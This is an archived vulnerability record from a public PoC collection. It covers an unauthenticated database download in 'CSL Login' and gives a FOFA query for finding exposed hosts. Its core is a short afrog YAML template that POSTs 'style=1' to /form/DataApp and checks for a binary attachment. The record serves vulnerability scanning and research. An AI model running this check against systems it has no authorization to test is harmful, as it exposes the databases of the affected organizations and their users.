---
title: 'csl-login-unauth-db-leak: CSL Login unauthorized DB Leak'
cve: ''
severity: 高危
type: ''
vendor: ''
product: csl login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/csl-login-unauth-db-leak.yaml
biupoc_url: https://poc.biu.life/ti/NJp1g6i7_456uguf5mDJ0517n2PQBnoQFVHhN_8KLA23-apx5woqwqFqHANtW9aojprTwfyOKwuTBlEvmKB116MeIfqLfUFl
references:
- https://www.brinztech.com/breach-alerts/brinztech-alert-the-alleged-database-of-csl-mobile-is-leaked/
---

# csl-login-unauth-db-leak: CSL Login unauthorized DB Leak

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NJp1g6i7_456uguf5mDJ0517n2PQBnoQFVHhN_8KLA23-apx5woqwqFqHANtW9aojprTwfyOKwuTBlEvmKB116MeIfqLfUFl) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：csl login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: "csl/login"

## PoC

```yaml
id: csl-login-unauth-db-leak

info:
  name: CSL Login unauthorized DB Leak
  author: xpoc
  severity: high
  verified: true
  description: |-
    fofa: "csl/login"
  reference:
    - https://nosec.org/home/detail/3032.html
  tags: essl,leak
  created: 2023/06/23

rules:
  r0:
    request:
      method: POST
      path: /form/DataApp
      body: style=1
    expression: |
      response.status == 200 && 
      response.headers["content-type"].contains("application/binary") && 
      response.body.bcontains(b"ZK") && 
      response.raw_header.bcontains(b"attachment")
expression: r0()
```

独立文件：[`pocs/2025/2025_csl-login-unauth-db-leak-csl-login-unauthorized-db-leak.yaml`](../../pocs/2025/2025_csl-login-unauth-db-leak-csl-login-unauthorized-db-leak.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/csl-login-unauth-db-leak.yaml
- https://www.brinztech.com/breach-alerts/brinztech-alert-the-alleged-database-of-csl-mobile-is-leaked/
